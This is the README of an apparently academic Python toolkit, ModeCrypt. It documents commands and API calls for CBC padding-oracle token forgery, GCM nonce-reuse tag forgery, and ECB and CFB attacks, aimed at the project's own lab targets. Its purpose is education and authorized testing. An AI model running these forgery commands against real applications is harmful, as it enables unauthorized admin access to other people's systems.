# ModeCrypt
### Cryptanalysis, Cryptographic Analysis & Attack Simulation Toolkit

<p align="center">
  <img src="assets/modecrypt-banner.jpg" alt="ModeCrypt Banner" width="100%">
</p>

<p align="center">
  <strong>A Python-based toolkit for exploring cryptographic algorithms, analyzing ciphertext, and simulating cryptographic attacks.</strong>
</p>

<p align="center">
  <img src="https://img.shields.io/badge/Status-Early%20Development-orange" alt="Project Status">
  <img src="https://img.shields.io/badge/Language-Python-blue" alt="Python">
  <img src="https://img.shields.io/badge/Project-Academic%20Research-purple" alt="Academic Research">
</p>

---

> **New here?** Read [HOW_TO_USE_CBC.md](HOW_TO_USE_CBC.md) for a beginner-friendly,
> step-by-step guide to running the CBC padding-oracle demo.

## About

**ModeCrypt** is a Python-based cryptography research and educational toolkit that combines cryptanalysis, cryptographic analysis, and attack simulation in one platform.

The project aims to help cybersecurity students, developers, penetration testers, and security researchers understand how cryptographic algorithms and encryption modes work, analyze encrypted data, and explore potential weaknesses through controlled experiments.

ModeCrypt focuses on two main components:

- **Cryptanalysis Engine** – analyzes ciphertext, encodings, hashes, and cryptographic characteristics.
- **Cryptographic Attack Engine** – provides controlled simulations and analysis of attacks against different encryption modes.

The project is currently in early development.

## Objectives

- Build a modular cryptanalysis toolkit.
- Analyze ciphertext and identify possible cryptographic characteristics.
- Explore weaknesses in commonly used encryption modes.
- Simulate cryptographic attacks in controlled environments.
- Provide understandable analysis results and reports.
- Support cybersecurity education and cryptographic research.

## Core Features

### 1. Cryptanalysis Engine

The Cryptanalysis Engine focuses on examining encrypted or encoded data and identifying useful characteristics.

| Module | Description |
|---|---|
| Encoding Analysis | Analyze and identify common data encodings. |
| Hash Analysis | Examine hash formats and identify possible hash algorithms. |
| Ciphertext Statistics | Analyze ciphertext characteristics and byte distributions. |
| Block Analysis | Examine block sizes, lengths, and block patterns. |
| Algorithm Analysis | Provide information about supported cryptographic algorithms. |
| Encryption Mode Analysis | Examine characteristics that may indicate encryption modes. |

*Analysis results are candidates and observations, not guaranteed identification of an algorithm or encryption mode.*

### 2. Cryptographic Attack Engine

The Cryptographic Attack Engine focuses on studying potential weaknesses in encryption modes through controlled attack simulations.

| Encryption Mode | Attack / Analysis | Description |
|---|---|---|
| CBC | Padding Oracle Attack | Explore CBC decryption weaknesses when an implementation exposes distinguishable padding-validation responses. |
| GCM | Nonce Reuse Analysis | Examine the security consequences of reusing a nonce with the same key. |
| GCM | Authentication Analysis | Study authentication-tag verification and related security weaknesses. |
| CTR | Keystream Reuse Analysis | Demonstrate the risks of reusing a nonce and counter sequence with the same key. |
| ECB | Repeated-Block Analysis | Examine repeated ciphertext blocks and patterns that can reveal plaintext structure. |
| CFB | Bit-Flipping Analysis | Explore ciphertext malleability and its effects on decrypted plaintext. |
| OFB | Keystream Analysis | Study keystream behavior and the risks associated with IV reuse. |

**Note:** These techniques do not mean every implementation of an encryption mode is vulnerable. Results depend on implementation details, key and nonce management, authentication, and the surrounding application.

## Project Architecture

ModeCrypt is designed with a modular architecture to make individual analysis and attack components easier to develop, test, and maintain.

```text
ModeCrypt/
├── src/
│   └── modecrypt/
│       ├── analysis/
│       │   ├── encoding.py
│       │   ├── hash_analysis.py
│       │   ├── statistics.py
│       │   ├── block_analysis.py
│       │   └── mode_detection.py
│       │
│       ├── attacks/
│       │   ├── cbc/
│       │   ├── gcm/
│       │   ├── ctr/
│       │   ├── ecb/
│       │   ├── cfb/
│       │   └── ofb/
│       │
│       ├── core/
│       ├── crypto/
│       ├── labs/
│       ├── reports/
│       ├── utils/
│       ├── cli.py
│       └── main.py
│
├── tests/
├── docs/
├── assets/
├── pyproject.toml
└── README.md
```

*The structure may change as development progresses.*

## Technology Stack

| Technology | Purpose |
|---|---|
| Python | Main programming language |
| PyCryptodome / Cryptography | Cryptographic operations, as selected for individual modules |
| Pytest | Automated testing |
| Git & GitHub | Version control and collaboration |
| Ruff | Code quality and linting |

## Team Members

ModeCrypt is developed by a team of two members.

| Member | Name | Main Responsibility |
|---|---|---|
| 1 | Hean Chhanun | Project Lead, Core Architecture, Cryptanalysis, and Attack Modules |
| 2 | Oeuy Omrin | Attack Module Development and Cryptographic Analysis |

### Attack Module Assignment

To maintain balanced development responsibilities, the six planned attack modules are divided equally.

**Hean Chhanun**
- CBC — Padding Oracle Attack
- GCM — Nonce Reuse Analysis
- CTR — Keystream Reuse Analysis

**Oeuy Omrin**
- ECB — Repeated-Block Analysis
- CFB — Bit-Flipping Analysis
- OFB — Keystream Analysis

Both members participate in research, testing, code review, documentation, and integration.

## Installation

### Requirements

- Python 3.10 or later
- Git
- pip

### Clone the repository

```bash
git clone https://github.com/YOUR_USERNAME/ModeCrypt-Team.git
cd ModeCrypt-Team
```

### Create a virtual environment

macOS / Linux:

```bash
python3 -m venv .venv
source .venv/bin/activate
```

Windows:

```powershell
python -m venv .venv
.venv\Scripts\activate
```

### Install ModeCrypt

```bash
python -m pip install -e .
```

## Usage

Use `assess` to generate a session-token report for a website. The command uses the website URL as a label and evaluates evidence you supply locally.

```bash
modecrypt assess https://app.example.com --item session-token
```

With only a URL, the report says the mode is `Unknown` and the result is `UNVERIFIED`.

### CBC assessment

Record findings from your application's configuration, code review, or approved QA checks in a local JSON file. For example, save this as `cbc-evidence.json`.

```json
{
  "mode": "CBC",
  "authenticated_before_decryption": true,
  "uniform_decryption_errors": true,
  "regular_user_denied_admin_access": false
}
```

Use a verified admin-only action when recording the regular-user authorization check. Omit a field or set it to `null` when evidence is unavailable.

```bash
modecrypt assess https://app.example.com --evidence cbc-evidence.json
```

The example produces an overall `FAIL` because the regular-user authorization check failed. The report shows `PASS` when every check passes and `UNVERIFIED` when evidence is incomplete and no check fails. Modes with a review still in development show `PENDING`.

### CBC attack core (authorized targets only)

The quickest way to see the whole CBC attack run is the included script. It
probes the endpoint, forges an admin token, verifies the admin page, and writes
the report:

```bash
./run_cbc.sh
```

Prefer a browser? The local web console shows live progress and results:

```bash
./run_web.sh
```

It opens `http://127.0.0.1:8000/` at the mode homepage, runs only on your
machine, and writes the same `cbc-attack-report.json`. The homepage shows four
available encryption-mode cards: **CBC**, **GCM**, **ECB**, and **CFB**. Click
any card to enter its console; **Back to Home** returns to the homepage. The
target fields are editable in the CBC and GCM pages, so you can test your own
authorized website without editing `oracle.json` — that file only provides the
starting defaults.

The default CBC config (`oracle.json`) points at
`https://shadsyn.tech/cbc-lab/check`; the old external CBC target config is
saved as `oracle-external.json`. For the CBC web console, copy a valid sample
token from `https://shadsyn.tech/cbc-lab/sample` into the **Token** field, or
let `run_cbc.sh` fetch it automatically.

Run only one stage if you prefer:

```bash
./run_cbc.sh probe   # detect the padding oracle
./run_cbc.sh forge   # forge and verify the token
```

The target, payload, cookie name, and verify marker are plain variables at the
top of `run_cbc.sh`. Change those values for a different authorized target.

The offline `assess` command never contacts the website. To check a specific
endpoint you are authorized to test, create an `oracle.json` file describing how
the application accepts and rejects a token:

```json
{
  "url": "https://app.example.com/api/session/validate",
  "method": "POST",
  "token_location": "json",
  "token_name": "token",
  "token_encoding": "base64",
  "accepted_status": [200],
  "rejected_markers": ["invalid padding", "decryption failed"],
  "delay": 0.1,
  "timeout": 10,
  "retries": 2,
  "retry_backoff": 0.5
}
```

`token_location` supports `header`, `cookie`, `query`, `json`, and `body`.
`body` requires a `body_template` containing the `{token}` placeholder.
`token_encoding` supports `base64`, `base64url`, `hex`, and `raw`.

`timeout` is the per-request wait in seconds, `delay` pauses between guesses,
and `retries` / `retry_backoff` retry transient timeouts and connection errors
with a linearly increasing pause. A request that still fails is reported as an
error rather than treated as a padding verdict. Both the CLI and the web page
let you adjust these settings; lower `--workers` (or **Workers**) if the target
is slow or overloaded.

Copy a session token from a request you made as a regular user, then probe the
endpoint before attempting decryption:

```bash
modecrypt cbc probe oracle.json --token "<token>" --token-encoding base64 --authorized
```

To keep the token out of shell history, save it to a file and use
`--token-file session.txt` instead of `--token`.

A `PADDING_ORACLE` verdict means the endpoint reliably distinguishes valid and
invalid padding. Do not continue on `NO_ORACLE` or `INCONCLUSIVE`. The probe
prints the website, item, mode, objective, probe count, verdict, and the
observed evidence.

### Forge a token from the command line

`cbc forge` encrypts a chosen plaintext with CBC-R, then optionally verifies it
against a page that only an admin should see. You do not need the original
session token for this step — only the confirmed oracle.

```bash
modecrypt cbc forge oracle.json \
  --payload '{"admin":1}' \
  --workers 8 \
  --verify-url https://app.example.com/dashboard \
  --cookie-name session \
  --verify-marker "Admin Vault" \
  --report cbc-attack-report.json \
  --authorized
```

- `--payload` is the exact plaintext you want the application to decrypt.
  `--payload-file` reads it from a file instead.
- `--workers` sends oracle guesses in parallel. Keep it modest so you do not
  overload the target.
- `--verify-url` requests that page with the forged token in the named cookie.
  `--verify-status` and `--verify-marker` define what "admin access" looks like
  in the response.
- `--report` writes a JSON report containing the website, item, mode, objective,
  payload, forged token, observed evidence, and outcome.

The command exits `0` on `SUCCESS` and `1` on `FAILED` or `UNVERIFIED`, and
prints every observation it used. Without `--verify-url` it classifies the
result from the oracle response alone: `200` is `SUCCESS`, `403` is `FAILED`,
and anything else is `UNVERIFIED`.

Full decryption and same-length field modification remain available as a Python
API because the field to change is application-specific:

```python
from pathlib import Path

from modecrypt.attacks.cbc.http_oracle import HttpOracleConfig, HttpPaddingOracle
from modecrypt.attacks.cbc.padding_oracle import PaddingOracleAttack

oracle = HttpPaddingOracle(
    HttpOracleConfig.from_json_file(Path("oracle.json")),
    authorized=True,
)
attack = PaddingOracleAttack(oracle, delay=0.1, workers=8)

plaintext = attack.decrypt_token(token, unpad=True)
# Change a same-length field, then re-encrypt:
forged = attack.encrypt_token(modified, pad=True)
```

The token must start with the 16-byte IV. `PaddingOracleAttack.encrypt`
implements CBC-R and can require thousands of oracle queries per block, so keep
the request rate low and the scope small.

A worked example against the authorized lab target, including the forged
`{"admin":1}` cookie and the dashboard evidence, is saved in
`cbc-attack-report.json`.

The runner ties the objective and verification into one result:

```python
from modecrypt.attacks.cbc.runner import CbcAttackPlan, run_cbc_attack

result = run_cbc_attack(
    token,
    oracle,
    CbcAttackPlan(
        objective="Regular user gains admin-only access",
        transform=make_admin_plaintext,   # bytes -> bytes, same length preferred
        verify=check_admin_action,        # forged token -> True/False/None
    ),
)
print(result.status)     # SUCCESS, FAILED, or UNVERIFIED
print(result.evidence)   # observed evidence for the report
```

Only test applications you own or have explicit written permission to assess.
`HttpPaddingOracle` refuses to send any request unless `authorized=True` is
passed.

### GCM attack core (authorized targets only)

GCM is authenticated encryption, so the CBC padding oracle does not apply. The
realistic failures are **broken tag verification** and **nonce reuse**. The GCM
module demonstrates both, including the **Forbidden Attack**, which recovers
the GHASH key `H` from two messages that share a nonce and then forges a valid
tag without knowing the AES key.

The default configuration (`gcm-oracle.json`) points at the authorized live lab
at `https://shadsyn.tech/crypto-lab/`:

- sample endpoint: `https://shadsyn.tech/crypto-lab/sample?msg={msg}`
- check endpoint: `https://shadsyn.tech/crypto-lab/check`
- admin verification page: `https://shadsyn.tech/crypto-lab/dashboard`

The lab reuses one nonce for every encryption and only compares the first two
bytes of the authentication tag. In the web console (`./run_web.sh`), open the
**GCM** card at `http://127.0.0.1:8000/gcm`.

A deliberately vulnerable local lab is also included as a fallback:

```bash
./run_gcm_lab.sh          # serves http://127.0.0.1:8070/
```

Use `gcm-oracle-local.json` instead of `gcm-oracle.json` to run against the
local lab.

Command-line examples against the live authorized lab:

```bash
export PYTHONPATH=src

# Collect two samples that share a nonce.
python3 -m modecrypt.main gcm sample gcm-oracle.json \
  --msg 'user=guest;role' --msg 'user=admin;role' --authorized > samples.json

# Is the tag actually verified?
python3 -m modecrypt.main gcm auth gcm-oracle.json --samples samples.json --authorized

# Nonce reuse and plaintext recovery.
python3 -m modecrypt.main gcm nonce-reuse gcm-oracle.json --samples samples.json \
  --known-index 0 --known-plaintext 'user=guest;role' --authorized

# Forbidden Attack: recover H, forge a tag, verify the admin page.
python3 -m modecrypt.main gcm forge gcm-oracle.json --samples samples.json \
  --known-index 0 --known-plaintext 'user=guest;role' \
  --payload '{"admin":1}' \
  --verify-url https://shadsyn.tech/crypto-lab/dashboard \
  --authorized
```

Each command prints the same report fields as CBC (`Website`, `Item`, `Mode`,
`Objective`, `Evidence`, `Outcome`) and can write a JSON report with
`--report`.

For a beginner walkthrough, see [HOW_TO_USE_GCM.md](HOW_TO_USE_GCM.md).

The current Forbidden Attack implementation supports one-block ciphertexts
(up to 16 bytes) with identical AAD, which is enough for a clear demonstration.
The GCM primitives are pure Python and are validated against NIST test vectors
in `tests/test_gcm_crypto.py`.

### ECB and CFB web labs

The web console also exposes the teammate-built ECB and CFB modules:

- **ECB (`/ecb`)** — detect repeated ciphertext blocks, run byte-at-a-time
  secret recovery (with or without an unknown random prefix), and perform
  cut-and-paste role forgery using local ECB oracles.
- **CFB (`/cfb`)** — flip a ciphertext byte to turn `admin=0` into `admin=1`,
  analyze the predictable byte flip and next-block corruption, and verify that
  an HMAC-protected CFB token rejects tampering.

Both pages run locally in the web console with an authorization checkbox. The
ECB and CFB modules use `pycryptodome` (listed in `pyproject.toml`); install it
with `python3 -m pip install -e .` if needed.

### Run tests

```bash
python -m unittest discover -s tests
```

When running from a source checkout without installing the package, set the
source path first:

```bash
PYTHONPATH=src python -m unittest discover -s tests
```

`src/modecrypt/core/assessment.py` maps reported modes to their review functions. The CBC review lives in `src/modecrypt/attacks/cbc/review.py`.

## Development and Contribution

We use GitHub to coordinate development and manage contributions.

### Branching Strategy

Each feature should be developed in its own branch.

Example:

```bash
git checkout -b feature/cbc-padding-oracle
```

### Development Workflow

1. Create or select a GitHub Issue.
2. Assign the task to a team member.
3. Create a feature branch.
4. Implement the assigned module.
5. Write and run tests.
6. Open a Pull Request.
7. Request code review from the other member.
8. Merge after review and successful testing.

### Development Principles

- Keep modules independent and reusable.
- Follow consistent Python coding standards.
- Include tests for new functionality.
- Document cryptographic concepts and assumptions.
- Explain limitations and security implications.
- Do not claim an attack succeeds without appropriate verification.

## Roadmap

- [x] Establish the project architecture.
- [ ] Develop the Cryptanalysis Engine.
- [x] Implement the CBC attack module.
- [x] Implement the GCM attack modules.
- [ ] Implement the CTR attack module.
- [x] Implement the ECB attack module.
- [x] Implement the CFB attack module.
- [ ] Implement the OFB attack module.
- [ ] Develop the command-line interface.
- [x] Add automated tests.
- [ ] Integrate analysis and attack modules.
- [ ] Improve documentation and reporting.

## Security and Ethical Use

ModeCrypt is intended for educational purposes, authorized security testing, and cryptographic research.

Users should only test systems, applications, and cryptographic implementations that they own or have explicit permission to assess.

The project is not intended to facilitate unauthorized access or attacks against third-party systems.

## Limitations

- Cryptographic analysis may produce multiple possible explanations.
- Ciphertext alone may not be sufficient to identify an algorithm or encryption mode.
- Attack success depends on the target implementation and its security properties.
- Demonstrations in controlled environments do not guarantee success against real-world systems.
- The toolkit is under active development, and features may change.

## License

The project license has not yet been selected. Licensing information will be added when the team makes a decision.

---

<p align="center">
  <strong>ModeCrypt</strong><br>
  Exploring Cryptography Through Analysis and Experimentation.
</p>
